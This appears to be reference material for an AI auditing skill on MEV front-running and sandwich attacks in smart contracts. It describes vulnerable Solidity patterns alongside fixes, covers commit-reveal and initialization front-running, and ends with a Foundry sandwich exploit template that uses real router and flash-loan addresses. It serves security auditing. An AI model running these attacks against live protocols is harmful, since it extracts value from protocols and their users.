# mev_frontrunning_dos: part a front running and sandwic

Reference material for the `mev_frontrunning_dos` skill, moved out of SKILL.md unchanged.

## Part A: Front-running and sandwiching (continued)
### Exploitation shapes

**Sandwich of a protocol swap.**
```solidity
// VULNERABLE: anyone can call; swaps all accumulated fees with minOut = 0
function sellProfits() external {
    router.exactInputSingle(ISwapRouter.ExactInputSingleParams({
        tokenIn: reward, tokenOut: weth, fee: 3000, recipient: address(this),
        deadline: block.timestamp, amountIn: bal, amountOutMinimum: 0, sqrtPriceLimitX96: 0 }));
}
// FIXED: owner/keeper-set min from a TWAP/Chainlink bound, real deadline passed by caller, restrict caller
```
Attack: front-run (buy `tokenOut`, push price), let `sellProfits` execute at the bad price, back-run
(sell). PoC proves profit net of fees/gas, and that the protocol received less than the oracle price.

**Just-in-time (JIT) liquidity** (Uniswap V3): add liquidity right before a swap and remove after to
steal fees from passive LPs. Protocol-level only if the protocol's own LP accounting is farmed
(fee distribution to pooled LPs without time-weighting). Usually design, not a bug.

**Front-run of a first-depositor / initialization.**
`initialize()` left callable on a proxy right after deployment: front-run to take ownership (deploy
and init in one tx via factory or constructor). Vault first-depositor inflation (see `defi_exploits`)
is also an ordering attack.

**Front-running reveals and "winner-takes-all" actions.**
- Commit-reveal flaws: commitment does not include `msg.sender` or a secret (anyone can copy the
  revealed value and reveal first); commit hash is of a low-entropy value (brute-forcable);
  reveal window can be skipped by never revealing when the outcome is bad (selective reveal);
  commit and reveal in the same block; commitments can be re-submitted after seeing others.
  Fix: `keccak256(abi.encode(msg.sender, value, salt))`, reveal in a later block, penalize non-reveal.
- Name/ENS-style registrations, bounties, "first to call wins" claims: copy the pending tx's calldata
  with higher gas and win. Real if the prize is value and not just a name.
- Liquidations and arbitrage: front-running is the *design*; report only if protocol's own incentive
  breaks (e.g. the liquidation bonus can be captured by one MEV bot permanently with no competition).
- Oracle update front-run: `updatePrice()` public + `borrow` in the next tx lets a searcher trade on a
  known-in-advance price move (latency arbitrage); real only when it gives risk-free extraction from the
  protocol, not from market participants who accepted oracle lag.

**Cross-block / multi-block MEV (PoS):** TWAP windows shorter than ~ a few blocks on thin pools can be
shifted by a builder proposing consecutive blocks. Feasible for rich validators; cost vs profit analysis
required. Mention, do not lead with it.

### Foundry sandwich PoC template

```solidity
// forge test --fork-url $RPC --fork-block-number N -vvv
contract SandwichPoC is Test {
    ISwapRouter router = ISwapRouter(0xE592427A0AEce92De3Edee1F18E0157C05861564);
    IProtocol p = IProtocol(0x...);
    function test_sandwich() public {
        deal(address(weth), attacker, 5_000 ether);
        uint256 protoBefore = p.expectedValue();                 // what protocol should get at fair price
        vm.startPrank(attacker);
        weth.approve(address(router), type(uint256).max);
        router.exactInputSingle(buy_params);                      // 1. front-run: push reward token price UP / WETH down
        vm.stopPrank();
        p.sellProfits();                                          // 2. victim tx (protocol-owned), minOut = 0
        vm.startPrank(attacker);
        router.exactInputSingle(sell_params);                     // 3. back-run: sell back
        vm.stopPrank();
        int256 profit = int256(weth.balanceOf(attacker)) - 5_000 ether;
        assertGt(profit, 0);                                      // net of 0.3% x2 fees; flash loan optional (Balancer 0-fee)
        assertLt(p.received(), protoBefore * 95 / 100);           // protocol lost > 5% vs fair price
    }
}
```
State the loop honestly: this is an upper bound; live MEV competition shifts most profit to the builder.
Use Balancer flash loan (`0xBA12222222228d8Ba445958a75a0704d566BF2C8`) if capital matters; `deal` is fine otherwise.
